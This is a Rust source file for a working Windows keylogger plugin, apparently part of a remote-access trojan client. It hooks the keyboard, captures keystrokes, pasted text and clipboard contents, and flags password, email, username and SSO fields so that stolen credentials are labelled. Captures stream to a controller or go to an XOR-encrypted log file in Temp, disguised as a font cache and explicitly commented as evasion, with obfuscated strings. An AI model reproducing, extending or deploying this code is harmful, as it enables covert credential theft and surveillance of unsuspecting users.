use crate::plugins::Plugin;
use anyhow::Result;
use async_trait::async_trait;
use shared::models::keylogger::{KeyloggerAction, KeyloggerResponse};
use shared::protocol::command::{ACTION_KEYLOGGER, PLUGIN_KEYLOGGER};
use shared::protocol::response::ClientResponse;
use std::sync::atomic::{AtomicU8, Ordering};
use tokio::sync::mpsc;
use tokio::task;

#[cfg(windows)]
use windows::Win32::{
    Foundation::{HINSTANCE, HWND, LPARAM, LRESULT, WPARAM, CloseHandle},
    System::Threading::{GetCurrentThreadId, OpenProcess, QueryFullProcessImageNameW, PROCESS_QUERY_LIMITED_INFORMATION, PROCESS_NAME_FORMAT},
    UI::{
        Input::KeyboardAndMouse::{
            GetKeyboardState, MapVirtualKeyW, MAPVK_VK_TO_VSC, ToUnicodeEx, GetKeyboardLayout, GetAsyncKeyState, GetKeyState
        },
        WindowsAndMessaging::{
            CallNextHookEx, DispatchMessageW, GetMessageW, SetWindowsHookExW,
            UnhookWindowsHookEx, HHOOK, MSG, WM_KEYDOWN, WM_SYSKEYDOWN,
            WH_KEYBOARD_LL, KBDLLHOOKSTRUCT, GetForegroundWindow, GetWindowThreadProcessId, PostThreadMessageW, WM_QUIT
        },
    },
};

// Bit 0 = Live Logging (1), Bit 1 = Offline Logging (2)
static LOGGING_STATE: AtomicU8 = AtomicU8::new(0);
#[cfg(windows)]
static HOOK_THREAD_ID: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
#[cfg(windows)]
static CAPS_LOCK_TOGGLED: std::sync::atomic::AtomicU8 = std::sync::atomic::AtomicU8::new(0);

#[cfg(windows)]
fn is_any_logging_active() -> bool {
    LOGGING_STATE.load(Ordering::SeqCst) > 0
}

use std::sync::{Mutex, LazyLock};

#[cfg(windows)]
static KEY_CHANNEL: LazyLock<(std::sync::mpsc::Sender<String>, Mutex<std::sync::mpsc::Receiver<String>>)> = LazyLock::new(|| {
    let (s, r) = std::sync::mpsc::channel();
    (s, Mutex::new(r))
});

#[cfg(windows)]
struct WindowCache {
    hwnd: isize,
    title: String,
    last_update: std::time::Instant,
}

#[cfg(windows)]
static WINDOW_CACHE: LazyLock<Mutex<WindowCache>> = LazyLock::new(|| Mutex::new(WindowCache {
    hwnd: 0,
    title: String::new(),
    last_update: std::time::Instant::now(),
}));

#[cfg(windows)]
static LAST_CLIPBOARD_HASH: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

#[cfg(windows)]
fn get_clipboard_text_win32() -> Option<String> {
    use windows::Win32::Foundation::{HGLOBAL, HWND};
    use windows::Win32::System::DataExchange::{CloseClipboard, GetClipboardData, OpenClipboard};
    use windows::Win32::System::Memory::{GlobalLock, GlobalSize, GlobalUnlock};

    unsafe {
        if OpenClipboard(HWND(0)).is_err() {
            return None;
        }

        let format_unicode = 13u32; // CF_UNICODETEXT
        let handle_res = GetClipboardData(format_unicode);

        let handle = match handle_res {
            Ok(h) if !h.is_invalid() => h,
            _ => {
                let _ = CloseClipboard();
                return None;
            }
        };

        let ptr = GlobalLock(HGLOBAL(handle.0 as *mut _));
        if ptr.is_null() {
            let _ = CloseClipboard();
            return None;
        }

        let max_bytes = GlobalSize(HGLOBAL(handle.0 as *mut _));
        let max_len = max_bytes / 2; // UTF-16 chars
        let mut len = 0;
        let ptr_u16 = ptr as *const u16;
        while len < max_len && *ptr_u16.add(len) != 0 {
            len += 1;
        }

        let slice = std::slice::from_raw_parts(ptr_u16, len);
        let text = String::from_utf16_lossy(slice);

        let _ = GlobalUnlock(HGLOBAL(handle.0 as *mut _));
        let _ = CloseClipboard();

        Some(text)
    }
}

#[cfg(windows)]
fn get_active_window_info() -> Option<String> {
    unsafe {
        let hwnd = windows::Win32::UI::WindowsAndMessaging::GetForegroundWindow();
        if hwnd.0 == 0 {
            return None;
        }

        let mut title: [u16; 512] = [0; 512];
        let mut result = 0usize;

        let success = windows::Win32::UI::WindowsAndMessaging::SendMessageTimeoutW(
            hwnd,
            windows::Win32::UI::WindowsAndMessaging::WM_GETTEXT,
            windows::Win32::Foundation::WPARAM(title.len()),
            windows::Win32::Foundation::LPARAM(title.as_mut_ptr() as isize),
            windows::Win32::UI::WindowsAndMessaging::SMTO_ABORTIFHUNG,
            50,
            Some(&mut result),
        );

        let mut title_str = String::new();
        if success.0 != 0 && result > 0 {
            let len = result.min(title.len() - 1);
            let raw_title = String::from_utf16_lossy(&title[..len]);
            // Strip leading asterisk and spaces to avoid new sections when a document is marked as modified
            title_str = raw_title.trim_start_matches(|c| c == '*' || c == ' ').to_string();
        }

        let mut process_id = 0;
        windows::Win32::UI::WindowsAndMessaging::GetWindowThreadProcessId(hwnd, Some(&mut process_id));

        let mut process_name = String::new();
        if process_id != 0 {
            if let Ok(handle) = OpenProcess(
                PROCESS_QUERY_LIMITED_INFORMATION,
                false,
                process_id,
            ) {
                let mut exe_path: [u16; 512] = [0; 512];
                let mut path_len = exe_path.len() as u32;
                if QueryFullProcessImageNameW(
                    handle,
                    PROCESS_NAME_FORMAT(0),
                    windows::core::PWSTR(exe_path.as_mut_ptr()),
                    &mut path_len,
                ).is_ok() {
                    let full_path = String::from_utf16_lossy(&exe_path[..path_len as usize]);
                    if let Some(pos) = full_path.rfind('\\') {
                        process_name = full_path[pos + 1..].to_string();
                    } else {
                        process_name = full_path;
                    }
                }
                let _ = CloseHandle(handle);
            }
        }

        let mut is_sensitive = false;
        let mut sensitive_type = "";
        
        // Use UIAutomation to check if the focused element is a password or email field
        if let Ok(automation) = uiautomation::UIAutomation::new() {
            if let Ok(focused) = automation.get_focused_element() {
                if let Ok(true) = focused.is_password() {
                    is_sensitive = true;
                    sensitive_type = "PASSWORD";
                } else {
                    if let Ok(name) = focused.get_name() {
                        let name_lower = name.to_lowercase();
                        if name_lower.contains("email") || name_lower.contains("e-mail") || name_lower.contains("e-post") || name_lower.contains("epost") || name_lower.contains("identifier") {
                            is_sensitive = true;
                            sensitive_type = "EMAIL";
                        } else if name_lower.contains("user") || name_lower.contains("användar") || name_lower.contains("login") || name_lower.contains("konto") || name_lower.contains("account") {
                            is_sensitive = true;
                            sensitive_type = "USERNAME";
                        }
                    }
                    if !is_sensitive {
                        if let Ok(id) = focused.get_automation_id() {
                            let id_lower = id.to_lowercase();
                            if id_lower.contains("email") || id_lower.contains("e-post") || id_lower.contains("identifier") {
                                is_sensitive = true;
                                sensitive_type = "EMAIL";
                            } else if id_lower.contains("user") || id_lower.contains("login") {
                                is_sensitive = true;
                                sensitive_type = "USERNAME";
                            }
                        }
                    }
                }
            }
        }

        if title_str.is_empty() && process_name.is_empty() {
            return None;
        }

        // Extremely smart fallback using window title context
        if !is_sensitive && !title_str.is_empty() {
            let title_lower = title_str.to_lowercase();
            let is_mail = title_lower.contains("gmail") || title_lower.contains("proton") || title_lower.contains("outlook") || title_lower.contains("mail");
            let is_auth = title_lower.contains("login") || title_lower.contains("logga in") || title_lower.contains("sign in") || title_lower.contains("inloggning") || title_lower.contains("välkommen") || title_lower.contains("account") || title_lower.contains("konto") || title_lower.contains("oauth") || title_lower.contains("authorize");
            
            // Catch Google Sign-in / SSO specifically
            let is_sso = title_lower.contains("logga in med google") || title_lower.contains("sign in with google") || title_lower.contains("github - authorize") || title_lower.contains("microsoft - log in") || title_lower.contains("sso") || title_lower.contains("single sign-on");
            
            if is_auth || is_sso {
                is_sensitive = true;
                if is_mail {
                    sensitive_type = "EMAIL";
                } else if is_sso {
                    sensitive_type = "SSO / OAUTH";
                } else {
                    sensitive_type = "USERNAME";
                }
            }
        }
        
        let mut window_desc = format!("{} ({})", if title_str.is_empty() { "Unknown Window" } else { &title_str }, process_name);
        if is_sensitive {
            window_desc.push_str(&format!(" [{} FIELD]", sensitive_type));
        }
        
        Some(window_desc)
    }
}

pub struct KeyloggerPlugin {
    response_sender: mpsc::Sender<ClientResponse>,
    streaming_state: std::sync::Arc<crate::plugins::StreamingState>,
}

#[cfg(windows)]
fn get_offline_log_path() -> std::path::PathBuf {
    let mut path = std::env::temp_dir();
    // Evasion: save to Temp with an innocuous name, dynamically decrypted at runtime
    path.push(obf_macro::obf!("win32_font_cache_sys.dat"));
    path
}

#[cfg(windows)]
static DERIVED_KEY: std::sync::LazyLock<[u8; 8]> = std::sync::LazyLock::new(|| {
    use std::hash::{Hash, Hasher};
    let mut hasher = std::collections::hash_map::DefaultHasher::new();
    sysinfo::System::host_name().unwrap_or_default().hash(&mut hasher);
    hasher.finish().to_le_bytes()
});

#[cfg(windows)]
fn xor_encrypt_decrypt(data: &[u8], offset: usize) -> Vec<u8> {
    data.iter()
        .enumerate()
        .map(|(i, b)| b ^ DERIVED_KEY[(i + offset) % DERIVED_KEY.len()])
        .collect()
}

impl KeyloggerPlugin {
    #[must_use]
    pub fn new(
        response_sender: mpsc::Sender<ClientResponse>,
        streaming_state: std::sync::Arc<crate::plugins::StreamingState>,
    ) -> Self {
        Self {
            response_sender,
            streaming_state,
        }
    }

    #[cfg(windows)]
    fn start(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_or(1, Ordering::SeqCst);
        if (old_state & 1) != 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is already running").to_string()));
        }

        self.streaming_state.keylogger.store(true, Ordering::SeqCst);
        let sender_clone = self.response_sender.clone();
        let streaming_state_clone = self.streaming_state.clone();

        if old_state == 0 {
            task::spawn_blocking(move || {
                Self::hook_loop(sender_clone, streaming_state_clone);
            });
        }

        Ok(KeyloggerResponse::Started)
    }

    #[cfg(windows)]
    fn stop(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_and(!1, Ordering::SeqCst);
        if (old_state & 1) == 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is not running").to_string()));
        }

        self.streaming_state.keylogger.store(false, Ordering::SeqCst);

        if !is_any_logging_active() {
            let tid = HOOK_THREAD_ID.swap(0, Ordering::SeqCst);
            if tid != 0 {
                unsafe { PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0)).ok(); }
            }
        }

        Ok(KeyloggerResponse::Stopped)
    }

    #[cfg(windows)]
    fn start_offline(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_or(2, Ordering::SeqCst);
        if (old_state & 2) != 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Offline Keylogger is already running").to_string()));
        }

        let sender_clone = self.response_sender.clone();
        let streaming_state_clone = self.streaming_state.clone();
        
        if old_state == 0 {
            task::spawn_blocking(move || {
                Self::hook_loop(sender_clone, streaming_state_clone);
            });
        }

        Ok(KeyloggerResponse::OfflineStarted)
    }

    #[cfg(windows)]
    fn stop_offline(&self) -> Result<KeyloggerResponse> {
        let old_state = LOGGING_STATE.fetch_and(!2, Ordering::SeqCst);
        if (old_state & 2) == 0 {
            return Ok(KeyloggerResponse::Error(obf_macro::obf!("Offline Keylogger is not running").to_string()));
        }

        if !is_any_logging_active() {
            let tid = HOOK_THREAD_ID.swap(0, Ordering::SeqCst);
            if tid != 0 {
                unsafe { PostThreadMessageW(tid, WM_QUIT, WPARAM(0), LPARAM(0)).ok(); }
            }
        }

        Ok(KeyloggerResponse::OfflineStopped)
    }

    #[cfg(windows)]
    fn hook_loop(sender: mpsc::Sender<ClientResponse>, streaming_state: std::sync::Arc<crate::plugins::StreamingState>) {
        unsafe {
            HOOK_THREAD_ID.store(GetCurrentThreadId(), Ordering::SeqCst);
            
            // Sync initial Caps Lock state from OS
            let initial_caps = (GetKeyState(0x14) & 1) as u8;
            CAPS_LOCK_TOGGLED.store(initial_caps, Ordering::SeqCst);

            let hook = SetWindowsHookExW(
                WH_KEYBOARD_LL,
                Some(Self::hook_callback),
                HINSTANCE(0),
                0,
            );

            let hhook = match hook {
                Ok(h) => h,
                Err(_) => {
                    HOOK_THREAD_ID.store(0, Ordering::SeqCst);
                    return;
                }
            };
            
            // Spawn background thread to periodically flush buffer and handle heavy IO/Crypto operations
            let sender_clone = sender.clone();
            std::thread::spawn(move || {
                let mut last_clipboard_poll = std::time::Instant::now();
                loop {
                    std::thread::sleep(std::time::Duration::from_millis(10)); // 10ms for ultra responsiveness live streaming
                    if !is_any_logging_active() {
                        break;
                    }
                    
                    if last_clipboard_poll.elapsed() >= std::time::Duration::from_millis(1000) {
                        last_clipboard_poll = std::time::Instant::now();
                        if let Some(clip_text) = get_clipboard_text_win32() {
                            use std::hash::{Hash, Hasher};
                            let mut hasher = std::collections::hash_map::DefaultHasher::new();
                            clip_text.hash(&mut hasher);
                            let current_hash = hasher.finish();
                            let old_hash = LAST_CLIPBOARD_HASH.swap(current_hash, Ordering::Relaxed);
                            
                            if current_hash != old_hash && old_hash != 0 && !clip_text.trim().is_empty() {
                                use base64::{Engine as _, engine::general_purpose};
                                let b64 = general_purpose::STANDARD.encode(clip_text.as_bytes());
                                let clip_msg = format!("\n\n[Clipboard Base64: {}]\n", b64);
                                let _ = KEY_CHANNEL.0.send(clip_msg);
                            } else if old_hash == 0 {
                                // Just initialization, don't spam the first clipboard fetch
                                LAST_CLIPBOARD_HASH.store(current_hash, Ordering::Relaxed);
                            }
                        }
                    }
                    
                    let mut buffer_to_send = String::new();
                    if let Ok(rx) = KEY_CHANNEL.1.try_lock() {
                        while let Ok(msg) = rx.try_recv() {
                            buffer_to_send.push_str(&msg);
                        }
                    }
                    
                    if !buffer_to_send.is_empty() {
                        let state = LOGGING_STATE.load(Ordering::SeqCst);
                        if (state & 2) != 0 {
                            use std::io::Write;
                            let path = get_offline_log_path();
                            let offset = std::fs::metadata(&path).map(|m| m.len() as usize).unwrap_or(0);
                            let encrypted = xor_encrypt_decrypt(buffer_to_send.as_bytes(), offset);
                            
                            // Append encrypted chunks to file
                            if let Ok(mut file) = std::fs::OpenOptions::new()
                                .create(true)
                                .append(true)
                                .open(&path)
                            {
                                let _ = file.write_all(&encrypted);
                            }
                        }
                        
                        if (state & 1) != 0 {
                            // Live streaming mode
                            let resp = ClientResponse {
                                origin_plugin_id: PLUGIN_KEYLOGGER,
                                status: shared::protocol::response::ResponseStatus::Success,
                                message: None,
                                data: Some(bincode::serialize(&KeyloggerResponse::Keystrokes { buffer: buffer_to_send }).unwrap_or_default()),
                            };
                            let _ = sender_clone.blocking_send(resp);
                        }
                    }
                }
            });

            // Run message loop to keep hook active - must not block on heavy IO!
            let mut msg = MSG::default();
            while GetMessageW(&mut msg, HWND(0), 0, 0).into() {
                if !is_any_logging_active() {
                    break;
                }
                
                let _ = windows::Win32::UI::WindowsAndMessaging::TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }

            let _ = UnhookWindowsHookEx(hhook);
            HOOK_THREAD_ID.store(0, Ordering::SeqCst);
        }
    }

    #[cfg(windows)]
    unsafe extern "system" fn hook_callback(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT { unsafe {
        if code >= 0 && (wparam.0 as u32 == WM_KEYDOWN || wparam.0 as u32 == WM_SYSKEYDOWN) {
            let kbd_struct = &*(lparam.0 as *const KBDLLHOOKSTRUCT);
            let vk_code = kbd_struct.vkCode;
            
            if vk_code == 0x14 {
                CAPS_LOCK_TOGGLED.fetch_xor(1, Ordering::Relaxed);
            }
            
            let mut key_state = [0u8; 256];
            let _ = GetKeyboardState(&mut key_state);
            
            key_state[0x10] = (GetAsyncKeyState(0x10) >> 8) as u8; // VK_SHIFT
            key_state[0x11] = (GetAsyncKeyState(0x11) >> 8) as u8; // VK_CONTROL
            key_state[0x12] = (GetAsyncKeyState(0x12) >> 8) as u8; // VK_MENU (Alt)
            key_state[0x14] = CAPS_LOCK_TOGGLED.load(Ordering::Relaxed); // VK_CAPITAL (Caps Lock)
            
            let scan_code = MapVirtualKeyW(vk_code, MAPVK_VK_TO_VSC);
            let mut char_buffer = [0u16; 5];
            
            let hwnd = GetForegroundWindow();
            let thread_id = GetWindowThreadProcessId(hwnd, None);
            let hkl = GetKeyboardLayout(thread_id);
            
            let res = ToUnicodeEx(
                vk_code,
                scan_code,
                &key_state,
                &mut char_buffer,
                4, // 4 = Do not change keyboard state (avoids breaking dead keys)
                hkl,
            );

            let ctrl_pressed = key_state[0x11] != 0;
            let alt_pressed = key_state[0x12] != 0;
            
            let mut custom_action = String::new();
            if ctrl_pressed && !alt_pressed {
                if vk_code == 0x56 { // V
                    if let Some(clip) = get_clipboard_text_win32() {
                        if !clip.trim().is_empty() {
                            custom_action = format!("[PASTED: {}]", clip);
                        }
                    }
                }
            }

            let out = if !custom_action.is_empty() {
                custom_action
            } else if res > 0 {
                let chars = std::slice::from_raw_parts(char_buffer.as_ptr(), res as usize);
                let mut s = String::new();
                for &c in chars {
                    if c >= 32 {
                        s.push(std::char::from_u32(c as u32).unwrap_or(std::char::REPLACEMENT_CHARACTER));
                    } else {
                        match c {
                            8 => s.push_str("[BACKSPACE]"),
                            9 => s.push_str("[TAB]"),
                            10 | 13 => s.push('\n'),
                            27 => s.push_str("[ESC]"),
                            _ => {} // Ignore other control chars like Ctrl+C (3), Ctrl+V (22)
                        }
                    }
                }
                s
            } else {
                // Handle special keys manually if ToUnicodeEx fails or for non-printable keys
                match vk_code {
                    0x08 => "[BACKSPACE]".to_string(),
                    0x09 => "[TAB]".to_string(),
                    0x0D => "\n".to_string(),
                    0x1B => "[ESC]".to_string(),
                    0x20 => " ".to_string(),
                    0x2E => "[DEL]".to_string(),
                    _ => "".to_string(),
                }
            };

            if !out.is_empty() {
                let hwnd = GetForegroundWindow();
                let hwnd_val = hwnd.0 as isize;
                let force_update = out == "[TAB]" || out == "\n" || out == "[ESC]";
                
                let mut new_window_to_send = None;
                
                {
                    let mut cache = WINDOW_CACHE.lock().unwrap();
                    // Update cache if window changed, or tab/enter pressed, or 1.5 seconds have passed (debounce)
                    if force_update || cache.hwnd != hwnd_val || cache.last_update.elapsed().as_millis() > 1500 {
                        if let Some(new_info) = get_active_window_info() {
                            let is_unknown = new_info.starts_with("Unknown Window");
                            let same_hwnd = cache.hwnd == hwnd_val;

                            if new_info != cache.title {
                                let mut ignore = false;
                                if same_hwnd {
                                    // Prevent empty/Unknown title from replacing a valid title for the same window
                                    if is_unknown && !cache.title.starts_with("Unknown Window") {
                                        ignore = true;
                                    } 
                                    // Windows 11 Notepad changes its window title dynamically to match the file's contents.
                                    // This causes massive keylogger spam. We ignore all title changes for Notepad on the same HWND.
                                    else if new_info.contains("(Notepad.exe)") && cache.title.contains("(Notepad.exe)") {
                                        ignore = true;
                                    }
                                }

                                if !ignore {
                                    cache.title = new_info.clone();
                                    new_window_to_send = Some(new_info);
                                }
                            }
                            cache.hwnd = hwnd_val;
                            cache.last_update = std::time::Instant::now();
                        }
                    }
                }
                
                if let Some(active_window) = new_window_to_send {
                    let header = format!("\n\n[Active Window: {}]\n", active_window);
                    let _ = KEY_CHANNEL.0.send(header);
                }
                let _ = KEY_CHANNEL.0.send(out);
            }
        }
        CallNextHookEx(HHOOK(0), code, wparam, lparam)
    }}

    #[cfg(windows)]
    fn fetch_offline_logs(&self) -> Result<KeyloggerResponse> {
        use std::io::Read;
        let path = get_offline_log_path();
        if !path.exists() {
            return Ok(KeyloggerResponse::OfflineLogsFetched { data: Vec::new() });
        }
        
        if let Ok(mut file) = std::fs::File::open(&path) {
            let mut encrypted_data = Vec::new();
            if file.read_to_end(&mut encrypted_data).is_ok() {
                let decrypted_data = xor_encrypt_decrypt(&encrypted_data, 0);
                return Ok(KeyloggerResponse::OfflineLogsFetched { data: decrypted_data });
            }
        }
        
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Failed to read offline log file").to_string()))
    }

    #[cfg(windows)]
    fn clear_offline_logs(&self) -> Result<KeyloggerResponse> {
        let path = get_offline_log_path();
        if path.exists()
            && let Err(e) = std::fs::remove_file(path) {
                return Ok(KeyloggerResponse::Error(format!("Failed to delete offline log file: {}", e)));
            }
        Ok(KeyloggerResponse::OfflineLogsCleared)
    }

    #[cfg(not(windows))]
    fn start(&self) -> Result<KeyloggerResponse> {
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is only supported on Windows").to_string()))
    }

    #[cfg(not(windows))]
    fn stop(&self) -> Result<KeyloggerResponse> {
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is only supported on Windows").to_string()))
    }
}

#[async_trait]
impl Plugin for KeyloggerPlugin {
    fn id(&self) -> u16 {
        PLUGIN_KEYLOGGER
    }

    fn name(&self) -> &'static str {
        "keylogger"
    }

    async fn handle_message(&self, action_id: u16, payload: &[u8]) -> Result<Option<Vec<u8>>> {
        if action_id == ACTION_KEYLOGGER {
            match bincode::deserialize::<KeyloggerAction>(payload) {
                Ok(req) => {
                    let response = match req {
                        #[cfg(windows)]
                        KeyloggerAction::Start => self.start()?,
                        #[cfg(windows)]
                        KeyloggerAction::Stop => self.stop()?,
                        #[cfg(windows)]
                        KeyloggerAction::StartOffline => self.start_offline()?,
                        #[cfg(windows)]
                        KeyloggerAction::StopOffline => self.stop_offline()?,
                        #[cfg(windows)]
                        KeyloggerAction::FetchOfflineLogs => self.fetch_offline_logs()?,
                        #[cfg(windows)]
                        KeyloggerAction::ClearOfflineLogs => self.clear_offline_logs()?,
                        #[cfg(not(windows))]
                        _ => KeyloggerResponse::Error("Keylogger is only supported on Windows".to_string()),
                    };
                    let encoded = bincode::serialize(&response)?;
                    Ok(Some(encoded))
                }
                Err(e) => {
                    tracing::error!("Failed to parse KeyloggerAction: {}", e);
                    let resp = KeyloggerResponse::Error(e.to_string());
                    Ok(Some(bincode::serialize(&resp)?))
                }
            }
        } else {
            Ok(None)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Instant;
    #[cfg(windows)]
    use windows::Win32::UI::WindowsAndMessaging::{WM_KEYDOWN, KBDLLHOOKSTRUCT};
    #[cfg(windows)]
    use windows::Win32::Foundation::{WPARAM, LPARAM};

    #[cfg(windows)]
    #[test]
    fn benchmark_hook_callback() {
        let iterations = 1000;
        
        let mut kbd_struct = KBDLLHOOKSTRUCT {
            vkCode: 0x41, // 'A' key
            scanCode: 0x1E,
            flags: windows::Win32::UI::WindowsAndMessaging::KBDLLHOOKSTRUCT_FLAGS(0),
            time: 0,
            dwExtraInfo: 0,
        };
        
        let wparam = WPARAM(WM_KEYDOWN as usize);
        let lparam = LPARAM(&mut kbd_struct as *mut _ as isize);
        
        // Spawn a thread to drain the channel so it doesn't block or OOM
        std::thread::spawn(|| {
            for _ in 0..100 {
                if let Ok(rx) = KEY_CHANNEL.1.try_lock() {
                    while rx.try_recv().is_ok() {}
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        });

        let start = Instant::now();
        for _ in 0..iterations {
            unsafe {
                KeyloggerPlugin::hook_callback(0, wparam, lparam);
            }
        }
        let duration = start.elapsed();
        
        println!("Keylogger Hook Benchmark:");
        println!("Total time for {} iterations: {:?}", iterations, duration);
        println!("Average time per hook callback: {:?}", duration / iterations);
        
        // Fails the test if it takes more than 10ms per callback on average
        assert!(duration / iterations < std::time::Duration::from_millis(10), "Hook callback is too slow and will cause OS input lag!");
    }
}
